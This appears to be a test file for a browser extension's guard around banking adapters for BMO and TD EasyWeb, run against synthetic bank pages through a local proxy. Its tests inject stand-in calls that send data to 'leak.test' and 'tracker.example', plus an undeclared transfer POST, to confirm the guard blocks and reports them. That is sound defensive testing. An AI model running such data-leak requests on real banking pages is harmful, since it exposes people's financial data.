// SPDX-License-Identifier: AGPL-3.0-or-later
// X-3a's bundled adapters (adapters/<name>/, ADR-1003, tests/helpers/bundled.mjs) in both browsers, as the
// release build bundles them: each gives on its synthetic pages exactly
// what its harness run in Node gives (its expected.json), and the guard
// holds its run to its manifest. Page code sending to a host the adapter
// doesn't declare reaches nothing and is named in the run's notice (the run
// goes on); page code sending a write the adapter doesn't declare reaches
// nothing and is named with its path, the run going on too (ADR-1002
// decision 26). Where a site's app breaks its session when the guard
// refuses a POST of its own, the fix is shown against a run before it: TD
// EasyWeb in the person's own tab (ADR-1002 decision 32) against a copy of
// it, where EasyWeb's page loads again and its notification POST is refused
// (the operator's report of 2026-12-19). The synthetic sites answer at the
// institutions' own hosts, through the test proxy only (sites.mjs): no
// request leaves the machine.

import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { after, before, describe, test } from 'node:test';

import { BROWSERS, expectedOf, readJson, runOn, Site, suite } from './harness.mjs';
import { ROOT } from './extension.mjs';
import { STREAMS } from '../helpers/bundled.mjs';

const ADAPTERS = path.join(ROOT, 'adapters');
/** Hosts the page's code sends to that no adapter declares: one the test build may reach, one it may not. */
const TRACKERS = 'https://tracker.example https://leak.test';
const names = STREAMS.x3a;

/** A manifest's host patterns, without their purposes (a host may be `{host, purpose}`, ADR-1009). */
const hostNames = (manifest) => manifest.hosts.map((h) => (typeof h === 'string' ? h : h.host));

/** The read POSTs BMO's own page sends while it is open, which its manifest declares. */
const BMO_PAGE_READS = [
  'https://www1.bmo.com/api/cdb/customer-product-and-service-directory/mysummary/getMySummary',
  'https://www1.bmo.com/api/cdb/correspondence/message/getCount',
];

/** The POST EasyWeb's own page sends as it loads, asking TD to send a notification: no read, so never declared. */
const TD_NOTIFICATION = 'https://easyweb.td.com/ms/uainq/v1/accounts/sendnotification?channel=SYNTHETIC';
/** TD EasyWeb as it ran before 1.2.2: its code and manifest, in a copy of the person's tab. */
const TD_COPY = 'test.td-easyweb-copy';

function adapterPackage(name) {
  const dir = path.join(ADAPTERS, name);
  const setup = readJson(path.join(dir, 'harness.json'));
  // Where it runs (its extension.json, ADR-1002 decision 32): the person's own tab, or a copy.
  const extension = path.join(dir, 'extension.json');
  const ownTab = fs.existsSync(extension) && readJson(extension).run_in === 'own_tab';
  return { name, manifest: readJson(path.join(dir, 'adapter.json')), setup, pages: path.resolve(dir, setup.pages), expected: readJson(path.join(dir, 'expected.json')), ownTab };
}

/**
 * What the page's own scripts do as it loads: send the headers the harness
 * says the page sends (to the adapter's first write on that host, else its
 * page), and set up what an adapter's page functions read (BMO: its key in
 * IndexedDB and its XSRF cookie, as tests/helpers/pages.mjs gives them in Node).
 */
function appScript(pkg, extra = '') {
  const { manifest, setup } = pkg;
  const sends = (setup.page.sent_headers || []).reduce((by, h) => ({ ...by, [h.host]: { ...by[h.host], [h.name]: h.value } }), {});
  const calls = Object.entries(sends).map(([host, headers]) => {
    const write = (manifest.writes || []).find((w) => new URL(w.url).hostname === host);
    const init = write ? { method: 'POST', headers: { ...headers, 'content-type': 'application/json' }, body: '{}' } : { headers };
    return `fetch(${JSON.stringify(write ? write.url : setup.page.url)}, ${JSON.stringify(init)}).catch(() => {});`;
  });
  const bmo = manifest.id !== 'ilconto.bmo' ? '' : `
    document.cookie = 'XSRF-TOKEN=xsrf%2Dsynthetic%2D4Lp; path=/; secure';
    const pair = await crypto.subtle.generateKey({ name: 'RSA-PSS', modulusLength: 2048, publicExponent: new Uint8Array([1, 0, 1]), hash: 'SHA-256' }, false, ['sign', 'verify']);
    const { kty, n, e } = await crypto.subtle.exportKey('jwk', pair.publicKey);
    await new Promise((resolve, reject) => {
      const open = indexedDB.open('biometric-plugin', 1);
      open.onupgradeneeded = () => open.result.createObjectStore('dpop-keys', { keyPath: 'userId' });
      open.onerror = () => reject(open.error);
      open.onsuccess = () => {
        const tx = open.result.transaction('dpop-keys', 'readwrite');
        tx.objectStore('dpop-keys').put({ userId: 'user-synthetic-1', privateKey: pair.privateKey, jwk: { kty, n, e, alg: 'PS256' } });
        tx.oncomplete = () => { open.result.close(); resolve(); };
      };
    });`;
  // BMO's app sends two read POSTs of its own while it is open (its summary and its
  // messages' count); refused, it ends the session (GBL/SESSION/001): its key gone, so the
  // adapter can sign nothing (the operator's notice of 2026-12-19).
  const session = manifest.id !== 'ilconto.bmo' ? '' : `
    {
      const said = await Promise.all(${JSON.stringify(BMO_PAGE_READS)}.map((url) => fetch(url, { method: 'POST', headers: { 'content-type': 'application/json' }, body: '{}' }).then((r) => r.ok, () => false)));
      if (!said.every(Boolean)) {
        localStorage.removeItem('dpopUserId');
        indexedDB.deleteDatabase('biometric-plugin');
        document.title = 'Your session has timed out (GBL/SESSION/001)';
      }
    }`;
  // EasyWeb's app, as it loads, POSTs its notification; refused, TD says it has technical issues
  // and ends the session, so every request after it is refused (the operator's report of 2026-12-19).
  const td = pkg.name !== 'td-easyweb' ? '' : `
    {
      const sent = await fetch(${JSON.stringify(TD_NOTIFICATION)}, { method: 'POST', headers: { 'content-type': 'application/json' }, body: '{}' }).then((r) => r.ok, () => false);
      if (!sent) {
        document.title = "We're sorry. Due to technical issues we are unable to process your request at this time (SYNTHETIC)";
        await fetch('/__test/td/end').catch(() => {});
      }
    }`;
  // `extra` runs in the run's tab only: the person's tab is opened first, and
  // its session storage (copied into the run's tab) is marked after it loaded.
  // Read as the script starts, before anything it waits for.
  const guarded = extra ? `if (runTab) {${extra}\n    }` : '';
  // In the person's own tab (ADR-1002 decision 32) the run never loads the page again: the app's
  // calls go on as the person uses it, and `extra` starts as the run's strip comes into the tab.
  if (pkg.ownTab) {
    return `(async () => {${bmo}${td}
    let did = false;
    // As soon as the strip is in (before the run's agent): a run as quick as TD's is over before a tick.
    const once = () => {
      if (did || document.querySelector('[data-ilconto-sign-in]') === null) return;
      did = true;${extra}
    };
    new MutationObserver(once).observe(document.documentElement, { childList: true, subtree: true });
    setInterval(async () => {
      if (document.querySelector('[data-ilconto-sign-in]') === null) return;${session}
      ${calls.join('\n      ')}
      once();
    }, 300);
  })();`;
  }
  return `(async () => {
    const runTab = sessionStorage.getItem('__ilcontoTestRun') === '1';${bmo}${session}${td}
    ${calls.join('\n    ')}
    ${guarded}
  })();`;
}

for (const name of BROWSERS) {
  describe(`X-3a's bundled adapters in ${name}`, { concurrency: false }, () => {
    let world;
    before(async () => {
      world = await suite(name, { variants: [{ from: 'td-easyweb', id: TD_COPY, manifest: (m) => m }] });
    });
    after(() => world.close());

    const reachedSince = (from, check) => world.sites.log.slice(from).filter((e) => e.url && !e.proxied && check(new URL(e.url), e));

    /** Whether TD's synthetic session ended (its page's notification refused): EasyWeb's APIs then refuse everything. */
    let tdEnded = false;
    /**
     * TD's older pages (ADR-1002 decision 43): when `closed`, its card and
     * eStatements calls are refused (400, as TD refuses a card's cycle)
     * until the run's tab opened their page, whose form hands the session on
     * (`POST /waw/api/ssologin`, answered with its 301 to the WAW app, as the
     * operator's trace of 2026-12-31 has it), and the WAW app there started
     * (pages/td-acct.js): its start (`starting`) is held until the run was
     * refused once after the page, as the real app's comes a second or
     * three after it loads, and the session opens at its last step (the
     * card's summary POST; Statements & Documents' `initialize`). `entry` is
     * the last page opened; `hops` each document the tab loaded on EasyWeb,
     * with its status; `calls` each `/waw/api/` request with its status.
     * `at` is the path of the tab's document: a `/waw/api/` request while it
     * is a NorthStar page (not `/waw/`) finds no WAW session (403) and breaks
     * the card's (`broken`, the request in `early`): its history is refused
     * (400) from then on, after its page too, the WAW app's own call as well,
     * as the operator's retest of 1.3.2 saw (2026-12-31).
     */
    const td = { closed: false, open: { card: false, statements: false }, entry: null, starting: null, hops: [], calls: [], at: null, broken: false, early: [] };
    const tdReset = () => Object.assign(td, { closed: false, open: { card: false, statements: false }, entry: null, starting: null, hops: [], calls: [], at: null, broken: false, early: [] });
    /** The WAW app's start, held until `refused()`. */
    const startOf = (which) => {
      let refused;
      const early = new Promise((resolve) => { refused = resolve; });
      return { which, early, refused };
    };

    /** A run of `name`'s adapter on its pages (from `start`, its harness's page), its page's scripts doing `extra` too. */
    async function run(pkg, extra, start = pkg.setup.page.url) {
      const { manifest, setup } = pkg;
      const origin = new URL(setup.page.url).origin;
      const sources = hostNames(manifest).map((h) => `https://${h}`).join(' ');
      // The page's own policy, as a bank's: scripts from itself only, its APIs
      // on its hosts, and the trackers it lets its code reach (which the guard blocks).
      world.sites.state.csp = `default-src 'self' ${sources} ${TRACKERS}; script-src 'self'; object-src 'none'`;
      world.sites.state.pages.set(`${origin}/__test/app.js`, { status: 200, type: 'text/javascript', body: Buffer.from(appScript(pkg, extra)) });
      // EasyWeb's NorthStar page only: its older pages and its WAW app are other apps (TD's notification is NorthStar's).
      const northstar = (url) => url.origin === origin && !(pkg.name === 'td-easyweb' && url.pathname.startsWith('/waw/'));
      world.sites.state.inject = (url) => (northstar(url) ? '<script src="/__test/app.js"></script>' : '');
      for (const url of BMO_PAGE_READS) world.sites.state.pages.set(url, { status: 200, type: 'application/json', body: Buffer.from('{"SYNTHETIC":true}') });
      tdEnded = false;
      /** EasyWeb's synthetic answer to the tab's and the run's requests. */
      const tdAnswer = async (req, body, url) => {
        if (url.pathname === '/__test/td/end') {
          tdEnded = true;
          return { status: 200, type: 'application/json', body: Buffer.from('{}') };
        }
        const page = world.sites.state.pages.get(url.href);
        if (page) return page;
        if (tdEnded && /^\/(ms|waw)\//.test(url.pathname)) return { status: 403, type: 'application/json', body: Buffer.from('{"SYNTHETIC":"session ended"}') };
        if (req.headers['sec-fetch-mode'] === 'navigate') td.at = url.pathname;
        else if (td.closed && url.pathname.startsWith('/waw/api/') && td.at !== null && !td.at.startsWith('/waw/')) {
          td.early.push(`${req.method} ${url.pathname}${url.search}`);
          td.broken = true;
          return { status: 403, type: 'application/json', body: Buffer.from('{"SYNTHETIC":"no WAW session"}') };
        }
        if (url.pathname === '/waw/ezw/servlet/TransferInFromNorthStarServlet') td.entry = url.search.includes('estatement') ? 'statements' : 'card';
        if (req.method === 'POST' && url.pathname === '/waw/api/ssologin') {
          if (td.closed && td.entry !== null) {
            td.starting?.refused();
            td.starting = startOf(td.entry);
          }
          return { status: 301, type: 'text/plain', headers: { location: '/waw/webui/acct/' }, body: Buffer.alloc(0) };
        }
        const starting = td.starting;
        if (starting !== null) {
          // The app's first step waits for the run's early ask; its last opens the session.
          if (url.pathname === '/waw/api/webbnkg/init/global') await starting.early;
          const last = starting.which === 'card' ? req.method === 'POST' && url.pathname === '/ms/clty/v1/summary/card' : url.pathname === '/waw/api/initialize';
          if (last) {
            td.open[starting.which] = true;
            td.starting = null;
          }
        }
        const started = url.pathname === '/waw/api/account/creditcard/details';
        const refused = { status: 400, type: 'application/json', body: Buffer.from('{"SYNTHETIC":"not open"}') };
        if (td.broken && url.pathname === '/waw/api/account/creditcard/transactions') return refused;
        for (const [which, path] of [['card', '/waw/api/account/creditcard/'], ['statements', '/waw/api/edelivery/']]) {
          if (td.closed && !td.open[which] && !started && url.pathname.startsWith(path)) {
            if (starting !== null && starting.which === which) starting.refused();
            return refused;
          }
        }
        return world.sites.state.site.respond(req.method, url, body, req.headers.authorization, req.headers['sec-fetch-mode'] === 'navigate');
      };
      if (pkg.name === 'td-easyweb') {
        world.sites.state.handlers.set('easyweb.td.com', async (req, body, url) => {
          const answer = await tdAnswer(req, body, url);
          const which = url.search.includes('estatement') ? ' (eStatements)' : url.search.includes('accountIdentifier=tdi-c4-SYNTHETIC') ? ' (card)' : '';
          if (req.headers['sec-fetch-mode'] === 'navigate') td.hops.push(`${req.method} ${url.pathname}${which} ${answer.status}`);
          else if (url.pathname.startsWith('/waw/api/')) td.calls.push(`${req.method} ${url.pathname}${url.search} ${answer.status}`);
          return answer;
        });
      }
      try {
        return await runOn(world, {
          site: new Site(pkg.pages),
          url: start,
          setup: { ...setup.page, session_storage: { ...setup.page.session_storage, __ilcontoTestRun: '1' } },
          adapter: { kind: 'bundled', id: manifest.id },
          since: setup.since,
          clock: setup.now === undefined ? undefined : { now: Date.parse(setup.now) },
        });
      } finally {
        td.starting?.refused();
        td.starting = null;
        world.sites.state.handlers.delete('easyweb.td.com');
        world.sites.state.inject = null;
        world.sites.state.csp = null;
      }
    }

    for (const adapter of names) {
      const pkg = adapterPackage(adapter);

      test(`${adapter} gives what its harness run gives`, async () => {
        const report = await run(pkg);
        assert.deepEqual(expectedOf(report), pkg.expected);
        assert.deepEqual(report.adapter, { kind: 'bundled', id: pkg.manifest.id, version: pkg.manifest.version });
        assert.equal(report.notice, null, 'nothing was blocked');
      });

      test(`${adapter}: the page's requests to hosts it doesn't declare reach nothing, and are named`, async () => {
        const from = world.sites.log.length;
        const report = await run(pkg, `
          fetch('https://leak.test/collect?data=1', { mode: 'no-cors' }).catch(() => {});
          fetch('https://tracker.example/pixel?data=2', { mode: 'no-cors' }).catch(() => {});`);
        assert.deepEqual(expectedOf(report), pkg.expected, 'the run goes on');
        assert.deepEqual(reachedSince(from, (u) => u.hostname === 'tracker.example' || u.hostname.endsWith('.test')), []);
        assert.deepEqual(world.sites.log.slice(from).filter((e) => e.connect && e.connect.endsWith('.test')), []);
        const hosts = report.notice.blocked.map((b) => b.host);
        for (const host of ['leak.test', 'tracker.example']) assert.ok(hosts.includes(host), `${host} in ${hosts.join()}`);
        assert.equal(report.notice.write, false);
      });

      test(`${adapter}: the page's own write it doesn't declare reaches nothing, is listed with its path, and the run goes on`, async () => {
        const host = hostNames(pkg.manifest)[0];
        const from = world.sites.log.length;
        const report = await run(pkg, `fetch('https://${host}/__test/undeclared/transfers?amount=1', { method: 'POST', body: 'amount=1' }).catch(() => {});`);
        assert.deepEqual(expectedOf(report), pkg.expected, 'the run goes on (the user\'s decision of 2026-11-29)');
        assert.deepEqual(reachedSince(from, (u) => u.pathname.startsWith('/__test/undeclared')), []);
        assert.equal(report.notice.write, false);
        assert.deepEqual(report.notice.page_writes, [`POST ${host}/__test/undeclared/transfers with a query`]);
        assert.doesNotMatch(JSON.stringify(report.notice), /amount=/);
      });
    }

    test("td-easyweb runs in the person's own tab, where EasyWeb's session holds; in a copy the guard refuses its page's notification and TD ends the session", async () => {
      const pkg = adapterPackage('td-easyweb');
      assert.equal(pkg.ownTab, true, 'td-easyweb says run_in own_tab');
      const mine = await run(pkg);
      assert.deepEqual(expectedOf(mine), pkg.expected);
      assert.equal(tdEnded, false, "the person's page sent its notification before the run, and nothing loaded it again");
      assert.equal(mine.notice, null);
      // As 1.2.1 ran: a copy of the tab, which loads EasyWeb's page again under the guard.
      const copy = await run({ ...pkg, ownTab: false, manifest: { ...pkg.manifest, id: TD_COPY } });
      assert.equal(tdEnded, true, 'the copy\'s page had its notification refused');
      assert.deepEqual([copy.result.outcome, copy.result.reason], ['signed_out', 'EasyWeb wants you to sign in']);
      assert.deepEqual(copy.outputs, {}, 'nothing read');
      // Blocked as a write the adapter knows the page sends, which isn't a read: never declared.
      const known = copy.notice.blocked.find((b) => b.known);
      assert.deepEqual(known.known, { method: 'POST', url: 'https://easyweb.td.com/ms/uainq/v1/accounts/sendnotification' });
      assert.equal(copy.notice.write, false);
      assert.ok(!(pkg.manifest.writes || []).some((w) => w.url.includes('sendnotification')), 'sendnotification is never declared as a write');
    });

    /** NorthStar's pages, which going back to Accounts Overview loads, with its transferout and notification POSTs. */
    const NORTHSTAR_PAGES = /OCATransferInServlet|FinancialSummaryServlet|^\/ui\/ew\/fs/;

    test("td-easyweb, started on NorthStar's Accounts Overview, opens a card's page before any /waw/api/ call (one there breaks the card's session), then Statements & Documents when refused, follows EasyWeb's way to its accounts app, and reads as before (ADR-1002 decision 43)", async () => {
      const pkg = adapterPackage('td-easyweb');
      tdReset();
      td.closed = true;
      const from = world.sites.log.length;
      try {
        const report = await run(pkg);
        const said = JSON.stringify({ result: report.result, logs: report.logs, hops: td.hops, calls: td.calls, early: td.early });
        // Nothing asked of /waw/api/ from NorthStar's page: the card's session is whole.
        assert.deepEqual([td.early, td.broken], [[], false], said);
        // The chain of the operator's trace of 2026-12-31, each page moving on by itself, for each page opened.
        const older = (route) => [
          'GET /waw/ezw/blank.jsp 200', `GET /waw/ezw/servlet/${route} 200`, 'POST /waw/api/ssologin 301', 'GET /waw/webui/acct/ 200',
        ];
        // The person's Accounts Overview first, loaded before the run; then the run's pages only.
        assert.equal(td.hops[0], `GET ${new URL(pkg.setup.page.url).pathname} 200`, said);
        assert.deepEqual(td.hops.slice(1), [
          'GET /waw/ezw/servlet/TransferInFromNorthStarServlet (card) 200', ...older('ca.tdbank.banking.servlet.AccountDetailsServlet'),
          'GET /waw/ezw/servlet/TransferInFromNorthStarServlet (eStatements) 200', ...older('com.td.estatement.servlet.EStatementAccountRepositoryServlet'),
        ], said);
        assert.deepEqual(td.open, { card: true, statements: true }, said);
        assert.deepEqual(expectedOf(report), pkg.expected);
        assert.equal(report.notice, null, 'nothing the pages sent was blocked: their SSO POST and the card summary are declared');
        // The WAW app's card summary, sent after the card's page only.
        const log = world.sites.log.slice(from).filter((e) => e.url && !e.proxied).map((e) => `${e.method} ${new URL(e.url).pathname}`);
        const summaries = log.map((e, i) => [e, i]).filter(([e]) => e === 'POST /ms/clty/v1/summary/card').map(([, i]) => i);
        assert.equal(summaries.length, 1, said);
        assert.ok(summaries[0] > log.indexOf('GET /waw/ezw/servlet/ca.tdbank.banking.servlet.AccountDetailsServlet'));
        assert.ok(summaries[0] < log.indexOf('GET /waw/ezw/servlet/com.td.estatement.servlet.EStatementAccountRepositoryServlet'));
        // No /waw/api/ request of any kind before the card's page.
        const firstApi = log.findIndex((e) => e.includes(' /waw/api/'));
        assert.ok(firstApi > log.indexOf('GET /waw/ezw/servlet/TransferInFromNorthStarServlet'), said);
        // Never back to Accounts Overview: nothing loaded NorthStar again, nor sent its POSTs.
        assert.deepEqual(td.hops.slice(1).filter((h) => NORTHSTAR_PAGES.test(h.split(' ')[1])), []);
        assert.ok(!log.some((e) => e.includes('/waw/api/common/transferout')), said);
        assert.equal(log.filter((e) => e.includes('/sendnotification')).length, 1, "the person's page's own, before the run");
        assert.equal(tdEnded, false, 'nothing loaded NorthStar again');
        assert.ok(report.logs.includes("opened the card's page in EasyWeb to read it (account 3)"), JSON.stringify(report.logs));
        assert.ok(report.logs.includes('opened Statements & Documents in EasyWeb to read the eStatements'));
        assert.ok(!report.logs.some((l) => l.startsWith("EasyWeb's page stopped")), 'each page reached the accounts app');
        // Each page's app started after its page loaded: the run's first ask then was refused (400), as
        // the operator's retest of 1.0.36 saw, and asked again once the app had started.
        const cycle0 = '/waw/api/account/creditcard/transactions?accountKey=tdk-c4&cycleId=0';
        const at = (call) => td.calls.indexOf(call);
        assert.equal(td.calls.find((c) => c.includes(cycle0)), `GET ${cycle0} 400`, said);
        assert.ok(at('GET /waw/api/account/creditcard/details?accountKey=tdk-c4 200') < at(`GET ${cycle0} 200`), said);
        // The eStatements asked from the WAW app the card's page left: refused, their page opened, refused while it started, read.
        const list = '/waw/api/edelivery/estmt/accountlist';
        assert.deepEqual(td.calls.filter((c) => c.includes(list)).slice(0, 2), [`GET ${list} 400`, `GET ${list} 400`], said);
        assert.ok(td.calls.lastIndexOf('GET /waw/api/initialize 200') < at(`GET ${list} 200`), said);
        assert.equal(report.logs.filter((l) => l === "EasyWeb's accounts app is still starting: asking again while it does").length, 2, said);
        // The person's tab is left where EasyWeb took it, open.
        assert.equal(new URL(report.personUrl).pathname, '/waw/webui/acct/');
      } finally {
        tdReset();
      }
    });

    test("td-easyweb, started in EasyWeb's WAW app (/waw/webui/acct/), asks first and opens each page only when refused, and reads as from Accounts Overview", async () => {
      const pkg = adapterPackage('td-easyweb');
      tdReset();
      td.closed = true;
      try {
        const report = await run(pkg, '', 'https://easyweb.td.com/waw/webui/acct/');
        const said = JSON.stringify({ result: report.result, logs: report.logs, hops: td.hops, calls: td.calls, early: td.early });
        assert.deepEqual([td.early, td.broken], [[], false], said);
        assert.equal(td.hops[0], 'GET /waw/webui/acct/ 200', said);
        assert.deepEqual(td.hops.filter((h) => h.includes('TransferInFromNorthStarServlet')), [
          'GET /waw/ezw/servlet/TransferInFromNorthStarServlet (card) 200', 'GET /waw/ezw/servlet/TransferInFromNorthStarServlet (eStatements) 200',
        ], said);
        // Each asked before its page (400, the WAW app's session not the card's yet), as 1.3.2 did.
        const cycle0 = '/waw/api/account/creditcard/transactions?accountKey=tdk-c4&cycleId=0';
        const firstCycle = td.calls.findIndex((c) => c.includes(cycle0));
        assert.equal(td.calls[firstCycle], `GET ${cycle0} 400`, said);
        assert.ok(td.calls.includes(`GET ${cycle0} 200`), said);
        assert.deepEqual(expectedOf(report), pkg.expected);
        assert.equal(report.notice, null);
        assert.equal(new URL(report.personUrl).pathname, '/waw/webui/acct/');
      } finally {
        tdReset();
      }
    });

    test("td-easyweb, when EasyWeb keeps refusing a card once its app has started, opens its page once more, then says so within seconds, with what to do", async () => {
      const pkg = adapterPackage('td-easyweb');
      // The card's session broken before the run (as a /waw/api/ call from NorthStar left it): refused after its page too.
      tdReset();
      Object.assign(td, { closed: true, broken: true });
      try {
        const began = Date.now();
        const report = await run(pkg);
        const took = Date.now() - began;
        const said = JSON.stringify({ result: report.result, logs: report.logs, calls: td.calls, took });
        const cycle0 = '/waw/api/account/creditcard/transactions?accountKey=tdk-c4&cycleId=0';
        assert.deepEqual(report.result.accounts.find((a) => a.account_id === 'tdk-c4'), { account_id: 'tdk-c4', reason: "EasyWeb refused the card's history: open the card in EasyWeb, then run again" }, said);
        // Its page twice, each followed by 4 s, then six asks (pauses of 0.25 to 2 s, about 6 s in all), not a minute's.
        assert.equal(td.calls.filter((c) => c.includes(cycle0)).length, 12, said);
        assert.equal(td.hops.filter((h) => h.includes('TransferInFromNorthStarServlet (card)')).length, 2, said);
        assert.ok(report.logs.includes("EasyWeb still refused the card's history, so the run opened the card's page again (account 3)"), said);
        assert.equal(report.result.outcome, 'partial', said);
        assert.ok(report.outputs.statements.length > 0, 'the eStatements are still read');
      } finally {
        tdReset();
      }
    });

    test('no rule of the guard is left once the runs end', async () => {
      const rules = await world.browser.send({ ilcontoTest: 'rules' });
      assert.deepEqual(rules.value, []);
    });
  });
}
